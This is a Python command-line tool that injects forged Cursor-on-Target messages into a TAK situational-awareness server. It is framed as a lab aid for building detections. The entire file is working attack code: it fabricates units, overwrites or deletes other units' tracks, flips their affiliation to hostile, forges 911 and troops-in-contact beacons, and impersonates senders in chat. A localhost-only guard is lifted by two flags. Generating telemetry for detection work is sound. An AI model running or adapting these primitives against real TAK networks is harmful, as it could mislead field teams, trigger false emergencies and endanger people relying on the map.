#!/usr/bin/env python3
# ---------------------------------------------------------------------------
# TAK-ATK lab CoT injector  —  LAB USE ONLY.
#
# Read docs/ETHICS-AND-AUTHORIZATION.md before running ANYTHING here.
#
# Purpose: generate the canonical post-compromise CoT misuse primitives against
# a LOCAL TAK server you stand up yourself, so you can capture telemetry and
# build/validate the detections in docs/DETECTION-THEMES.md. Every value is
# fabricated. This is a detection-engineering aid, not a weapon:
#   * Targets 127.0.0.1 by default.
#   * REFUSES to send to a non-private/non-loopback address (IPv4 or IPv6)
#     unless you pass --allow-remote AND --i-have-authorization.
#   * Does nothing novel: pytak/takproto/node-CoT/forcedelete already do all of
#     this in public. It exists so defenders can see what it looks like on the
#     wire and in logs.
#
# It does NOT scan, does NOT mass-target, does NOT evade detection. It is
# deliberately loud.
# ---------------------------------------------------------------------------
import argparse
import datetime as dt
import ipaddress
import socket
import ssl
import sys
import time
import uuid
import xml.sax.saxutils as su

BANNER = """\
========================================================================
 TAK-ATK lab injector — LAB USE ONLY. Authorized testing of systems you
 own or have written permission to assess. See docs/ETHICS-AND-AUTHORIZATION.md
========================================================================"""


def x(v):
    """Escape a user-supplied value for safe interpolation into XML (text or
    double-quoted attribute). Prevents a stray &, <, >, or " from producing
    malformed CoT."""
    return su.escape(str(v), {'"': "&quot;"})


def utc(offset_s=0.0):
    return (dt.datetime.now(dt.timezone.utc) + dt.timedelta(seconds=offset_s)) \
        .strftime("%Y-%m-%dT%H:%M:%SZ")


def event(uid, ctype, lat, lon, hae="100.0", how="m-g",
          stale_s=300, ce="9.0", le="9.0", detail="", start_offset=0):
    """Build one CoT 2.0 XML event. `detail` is already-built XML; identity/type
    are escaped here in case they carry user input."""
    t = utc(start_offset)
    return (
        f'<event version="2.0" uid="{x(uid)}" type="{x(ctype)}" how="{x(how)}" '
        f'time="{t}" start="{t}" stale="{utc(start_offset + stale_s)}">'
        f'<point lat="{lat}" lon="{lon}" hae="{hae}" ce="{ce}" le="{le}"/>'
        f'<detail>{detail}</detail></event>'
    )


# ---- technique primitives (each returns a list of CoT XML strings) ----------

def pli(a):  # a legitimate-looking position report (baseline / "benign" traffic)
    d = (f'<contact callsign="{x(a.callsign)}" endpoint="*:-1:stcp"/>'
         f'<__group name="Cyan" role="Team Member"/>'
         f'<takv device="LabPixel" platform="ATAK-CIV" version="0.0-lab"/>'
         f'<track course="90.0" speed="1.4"/><status battery="88"/>')
    return [event(a.uid, "a-f-G-U-C", a.lat, a.lon, detail=d)]


def ghost(a):  # TAK-IMP-002: inject N fabricated units that are not on the roster
    out = []
    for i in range(a.count):
        guid = f"GHOST-{i:04d}-{uuid.uuid4().hex[:6]}"
        ctype = "a-h-G" if a.hostile else "a-f-G-U-C"
        d = f'<contact callsign="LAB-GHOST-{i:04d}"/><remarks>fabricated</remarks>'
        out.append(event(guid, ctype, a.lat + i * 0.001, a.lon + i * 0.001, detail=d))
    return out


def hijack(a):  # TAK-IMP-001: overwrite a victim uid's position (last-write-wins)
    d = f'<contact callsign="{x(a.callsign)}"/><remarks>position overwrite (lab)</remarks>'
    return [event(a.target_uid, "a-f-G-U-C", a.lat, a.lon, detail=d)]


def affiliation(a):  # TAK-IMP-003: re-emit an existing uid with flipped affiliation
    d = '<contact callsign="LAB-FLIP"/><remarks>affiliation flip (lab)</remarks>'
    return [event(a.target_uid, a.new_type, a.lat, a.lon, detail=d)]


def delete(a):  # TAK-IMP-005: force-delete another item via t-x-d-d
    uid = f"DEL-{uuid.uuid4().hex[:8]}"
    d = f'<link uid="{x(a.target_uid)}" relation="p-p" type="a-f-G"/><__forcedelete/>'
    return [event(uid, "t-x-d-d", "0.0", "0.0", how="h-e", detail=d)]


# The <emergency> detail uses ATAK's human-readable type strings (not the CLI token).
EMERG_DETAIL = {"911": "911 Alert", "tic": "Troops In Contact", "pan": "Ring The Bell"}
EMERG_TYPE = {"911": "b-a-o-tbl", "tic": "b-a-o-opn", "pan": "b-a-o-pan", "cancel": "b-a-o-can"}


def emergency(a):  # TAK-IMP-006: forged emergency beacon (911 / TIC / pan / cancel)
    ctype = EMERG_TYPE[a.kind]
    if a.kind == "cancel":
        emerg = f'<emergency cancel="true">{x(a.callsign)}</emergency>'
    else:
        emerg = f'<emergency type="{x(EMERG_DETAIL[a.kind])}">{x(a.callsign)}</emergency>'
    d = (f'<contact callsign="{x(a.callsign)}"/>{emerg}'
         f'<link uid="{x(a.callsign)}" type="a-f-G-U-C" relation="p-p"/>')
    return [event(a.callsign, ctype, a.lat, a.lon, how="h-e", detail=d)]


def chat(a):  # TAK-DEC-002: GeoChat impersonating another sender
    # ATAK GeoChat is CoT type "b-t-f"; uid form "GeoChat.<sender>.<room>.<id>".
    mid = uuid.uuid4().hex[:8]
    uid = f"GeoChat.{a.spoof}.All Chat Rooms.{mid}"
    d = (f'<__chat id="All Chat Rooms" chatroom="All Chat Rooms" '
         f'senderCallsign="{x(a.spoof)}" groupOwner="false">'
         f'<chatgrp id="All Chat Rooms" uid0="{x(a.spoof)}"/></__chat>'
         f'<link uid="{x(a.spoof)}" type="a-f-G-U-C" relation="p-p"/>'
         f'<remarks source="BAO.F.{x(a.spoof)}">{x(a.text)}</remarks>'
         f'<__serverdestination/>')
    return [event(uid, "b-t-f", a.lat, a.lon, how="h-e", detail=d)]


def replay(a):  # TAK-RPL-001: re-emit a uid with stale pushed far into the future
    d = (f'<contact callsign="LAB-REPLAY"/>'
         f'<remarks>ghost persistence: stale +{a.stale_s}s (lab)</remarks>')
    return [event(a.uid, "a-f-G-U-C", a.lat, a.lon, stale_s=a.stale_s, detail=d)]


PRIMITIVES = {
    "pli": pli, "ghost": ghost, "hijack": hijack, "affiliation": affiliation,
    "delete": delete, "emergency": emergency, "chat": chat, "replay": replay,
}


# ---- transport --------------------------------------------------------------

def _is_ip_literal(host):
    try:
        ipaddress.ip_address(host)
        return True
    except ValueError:
        return False


def resolve_addrs(host):
    """Resolve host to the set of concrete IPs (IPv4 + IPv6). None on failure."""
    try:
        infos = socket.getaddrinfo(host, None)
    except OSError:
        return None
    return {ipaddress.ip_address(i[4][0]) for i in infos}


def all_private(ips):
    return bool(ips) and all(ip.is_private or ip.is_loopback or ip.is_link_local
                             for ip in ips)


def send(a, events):
    ips = resolve_addrs(a.host)
    if ips is None:
        sys.exit(f"[ERROR] cannot resolve host: {a.host}")
    if not all_private(ips) and not (a.allow_remote and a.i_have_authorization):
        sys.exit(f"[REFUSED] {a.host} resolves to a non-private address. This is a "
                 f"lab tool. If you are authorized to test a remote host, pass "
                 f"--allow-remote --i-have-authorization. See "
                 f"docs/ETHICS-AND-AUTHORIZATION.md")

    target_ip = str(sorted(ips, key=str)[0])   # connect to the address we vetted
    ip_literal = _is_ip_literal(a.host)
    try:
        raw = socket.create_connection((target_ip, a.port), timeout=10)
        if a.tls:
            ctx = ssl.create_default_context()
            if a.cafile:
                ctx.load_verify_locations(a.cafile)
            if a.cert and a.key:
                ctx.load_cert_chain(a.cert, a.key)
            if a.insecure:                       # self-signed lab CA, no verification
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            elif ip_literal:                     # can't hostname-verify a bare IP
                ctx.check_hostname = False       # (chain is still verified via cafile)
            sock = ctx.wrap_socket(raw, server_hostname=None if ip_literal else a.host)
        else:
            sock = raw
    except (OSError, ssl.SSLError) as e:
        sys.exit(f"[ERROR] connect/TLS to {a.host}:{a.port} failed: {e}\n"
                 f"        Is the server running? Does --no-tls match the port "
                 f"(8088 cleartext vs 8089 TLS)? For a self-signed lab CA use --insecure.")

    print(BANNER)
    print(f"[*] {a.subcmd} -> {'tls' if a.tls else 'tcp'}://{a.host}:{a.port}  "
          f"({len(events)} event(s))")
    # TAK Server accepts unframed, newline-delimited legacy CoT XML (protocol v0) on
    # the stream input, so no 0xbf framing is emitted. See README for protobuf/mesh.
    try:
        for e in events:
            sock.sendall((e + "\n").encode())
            print("    sent:", e[:110], "...")
            time.sleep(a.delay)
    except (OSError, ssl.SSLError) as e:
        sys.exit(f"[ERROR] send failed mid-stream: {e}")
    finally:
        sock.close()


# ---- CLI --------------------------------------------------------------------

def build_parser():
    # One flat parser: every flag is position-independent (works before OR after the
    # subcommand), which avoids the argparse `parents=` subparser-clobber pitfall.
    p = argparse.ArgumentParser(description="TAK-ATK lab CoT injector (LAB USE ONLY)")
    p.add_argument("subcmd", choices=sorted(PRIMITIVES), help="technique primitive to emit")
    # transport / safety
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8089)
    p.add_argument("--cert")
    p.add_argument("--key")
    p.add_argument("--cafile", help="trust this CA (use INSTEAD of --insecure for a verified lab path)")
    p.add_argument("--insecure", action="store_true", help="skip TLS verify (self-signed lab CA)")
    p.add_argument("--no-tls", dest="tls", action="store_false", help="plaintext (lab 8088)")
    p.add_argument("--delay", type=float, default=0.2)
    p.add_argument("--dry-run", action="store_true",
                   help="print the CoT events and exit; connect to nothing")
    p.add_argument("--allow-remote", action="store_true")
    p.add_argument("--i-have-authorization", action="store_true")
    p.add_argument("--lat", type=float, default=12.3456)
    p.add_argument("--lon", type=float, default=-98.7654)
    # primitive-specific (all optional; per-primitive requirements validated in main)
    p.add_argument("--uid", default="LAB-ALPHA-1")
    p.add_argument("--callsign", default="LAB-ALPHA")
    p.add_argument("--count", type=int, default=5)
    p.add_argument("--hostile", action="store_true")
    p.add_argument("--target-uid")
    p.add_argument("--new-type", default="a-h-G")
    p.add_argument("--kind", choices=["911", "tic", "pan", "cancel"], default="911")
    p.add_argument("--spoof", default="LAB-COMMAND")
    p.add_argument("--text", default="[lab] disregard previous order")
    p.add_argument("--stale-s", type=int, default=86400)
    return p


def main():
    p = build_parser()
    a = p.parse_args()
    if a.subcmd in ("hijack", "affiliation", "delete") and not a.target_uid:
        p.error(f"the '{a.subcmd}' primitive requires --target-uid")
    events = PRIMITIVES[a.subcmd](a)
    if a.dry_run:
        print(BANNER)
        print(f"[dry-run] {a.subcmd}: {len(events)} event(s) — nothing sent\n")
        for e in events:
            print(e)
        return
    send(a, events)


if __name__ == "__main__":
    main()
